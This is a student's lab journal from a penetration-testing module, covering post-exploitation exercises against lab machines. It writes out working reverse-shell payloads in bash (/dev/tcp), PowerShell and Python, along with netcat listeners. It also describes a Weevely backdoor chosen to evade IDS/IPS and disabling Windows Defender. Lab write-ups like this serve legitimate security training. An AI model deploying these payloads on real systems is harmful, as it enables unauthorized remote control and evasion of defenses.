**Page contains journal entries and troubleshooting steps for the labs and activities completed in this module.**

## Weevely
Webshells like `simple-backdoor.php` are effective but are not terribly stealthy.  Basic IDS/IPS systems will be able to detect "shell-like" behavior by seeing content that looks like commands, prompts and sensitive files like /etc/passwd. Kali has a built in tool that can help us get past this. Weevely is a stealth PHP web shell that simulate telnet-like connection. It is an essential tool for web application post exploitation, and can be used as stealth backdoor or as a web shell to manage legit web accounts, even free hosted ones.

We will use this tool in order to start a new backdoor session on Pippin. Creating the backdoor can be done with `weevely generate <password> <path>`, as seen here:

![image](https://user-images.githubusercontent.com/31737046/138900775-985166f9-5318-40ff-b8b1-3bc149e633e3.png)

This creates a PHP file that we can then place on a machine in order to execute our attack, after placing this on Pippin's FTP server we can run `weevely <ip-address+path> <password>` in order to get into the machine:

![image](https://user-images.githubusercontent.com/31737046/138901078-80302b01-c362-4763-87c6-f2a48fc0825d.png) 

The advantage that we saw from the other `simple-backdoor.php` is that the traffic on Weevely is being encrypted so that normal IDS/IPS cannot detect it as easily as a basic backdoor.

## Connecting with NetCat
To connect to our Rocky server, we have to run two seperate commands. First, start a NetCat listening session:

![image](https://user-images.githubusercontent.com/31737046/138902752-11173108-34dd-4bd6-aab3-31e1932626e5.png)

Then, connect to the session using this command:

![image](https://user-images.githubusercontent.com/31737046/138902853-5c5e653e-84e5-4741-a29b-a9c0b8e17fdf.png)

From here, we can utilize this as a reverse shell and run commands on our session.

## Attacking Pippin
We can use this NetCat reverse shell on Pippin as well, by utilizing a previously placed backdoor we can place a malicious script that looks for NetCat sessions and execute it through the backdoor.

After creating a script named `wa.sh` that contained `/bin/bash -i >& /dev/tcp/<wg0-ip>/4449 0>&1`. We placed the file inside of the `upload` directory that Pippin has. 

From here we can change the permissions and run it, which starts up the server:

![image](https://user-images.githubusercontent.com/31737046/138904937-6d7016a0-1657-4c5c-8605-0884d8e814fa.png)

After the listener is running, we open a new terminal and connect using `nc -nlv -p 4449`:

![image](https://user-images.githubusercontent.com/31737046/138905134-62981a70-e686-4832-aafd-d65dada715e1.png)

From here, we have another way into Pippin.

## Windows Powershell Reverse Shell
We were given this code, which creates a NetCat server on Powershell:
```
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('10.0.17.138','4449'); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

Windows Defender will block this by default, so we need to disable it by going to **Windows Security**. Once it is turned off we can run the script via the command line and start the listener on Kali with `nc -nlv -p 4449`. These steps look like this: 

![image](https://user-images.githubusercontent.com/31737046/138907864-8f33a1dd-072d-451c-a524-bb656b7942d1.png)
![image](https://user-images.githubusercontent.com/31737046/138907620-c5867719-eb0a-47cc-a5ac-bb49416b4ba1.png)

## Python Reverse Shell
We can also utilize Python to start up reverse shells, using some links found online, I was able to generate this as a one liner that would start up one half of the NetCat process:
```
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("<ip>",<port>));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
```
Make sure that there is a listener, and the one-liner should connect you to the machine. 
